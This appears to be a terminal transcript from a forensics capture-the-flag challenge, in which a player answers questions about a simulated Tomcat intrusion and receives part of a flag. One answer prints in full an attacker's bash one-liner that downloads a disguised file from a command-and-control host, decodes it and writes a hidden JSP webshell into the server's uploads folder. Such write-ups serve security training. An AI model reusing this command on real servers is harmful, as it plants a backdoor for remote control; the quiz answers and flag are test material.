```bash
zenniskayy@ZennisKayy:~$ nc chall.blackpinker.com 20266

ooooo   ooooo   .oooooo.   ooo        ooooo ooooo     ooo  .oooooo..o
`888'   `888'  d8P'  `Y8b  `88.       .888' `888'     `8' d8P'    `Y8
 888     888  888           888b     d'888   888       8  Y88bo.
 888ooooo888  888           8 Y88. .P  888   888       8   `"Y8888o.
 888     888  888           8  `888'   888   888       8       `"Y88b 8888888
 888     888  `88b    ooo   8    Y     888   `88.    .8'  oo     .d8P
o888o   o888o  `Y8bood8P'  o8o        o888o    `YbodP'    8""88888P'
                                                                                                                                                                                            
  .oooooo.   ooooooooooooo oooooooooooo
 d8P'  `Y8b  8'   888   `8 `888'     `8
888               888       888
888               888       888oooo8
888               888       888    "
`88b    ooo       888       888
 `Y8bood8P'      o888o     o888o

Answer all the questions correctly to retrieve the flag.

What is the IP address of the threat actor?
Answer: 172.28.13.20
Correct!

How many ports were scanned by the attacker?
Answer: 100
Correct!

What tool did the attacker use to perform fuzzing?
Answer: ffuf
Correct!

What is the C2 domain (domain:port)?
Answer: assets-acme-cdn.com:9001
Correct!

What is the command did the attacker make the victim to run?
Answer: bash -c {curl,-fsSL,http://assets-acme-cdn.com:9001/assets/crm-cache.crt,-o,/opt/acme-crm/runtime/.crm-cache.crt};{grep,-v,CERTIFICATE,/opt/acme-crm/runtime/.crm-cache.crt}|{base64,-d}>/usr/local/tomcat/webapps/ROOT/uploads/.crm-cache.jsp
Correct!

What is the name of the first malicious file did the victim download to the system?
Answer: crm-cache.crt
Correct!

What is the MITRE ATT&CK Technique of the technique that the attacker used to plant the webshell?
Answer: T1140 
Correct!

Nonce (in hex)?
Answer: b7a31dc90e2445a8f0c11729
Correct!

What is the MITRE ATT&CK ID technique that the attacker used to exfiltrate files from the victim?
Answer: T1030
Correct!

Finally, what CVE did the attacker utilize? (CVE-XXXX-XXXXX)?
Answer: CVE-2025-24813
Correct!

Congratulations! Here is your flag: _and_st1ll_h4rdc0ded_k3ys_iz_w1ld}
You should've had the first part already right?

```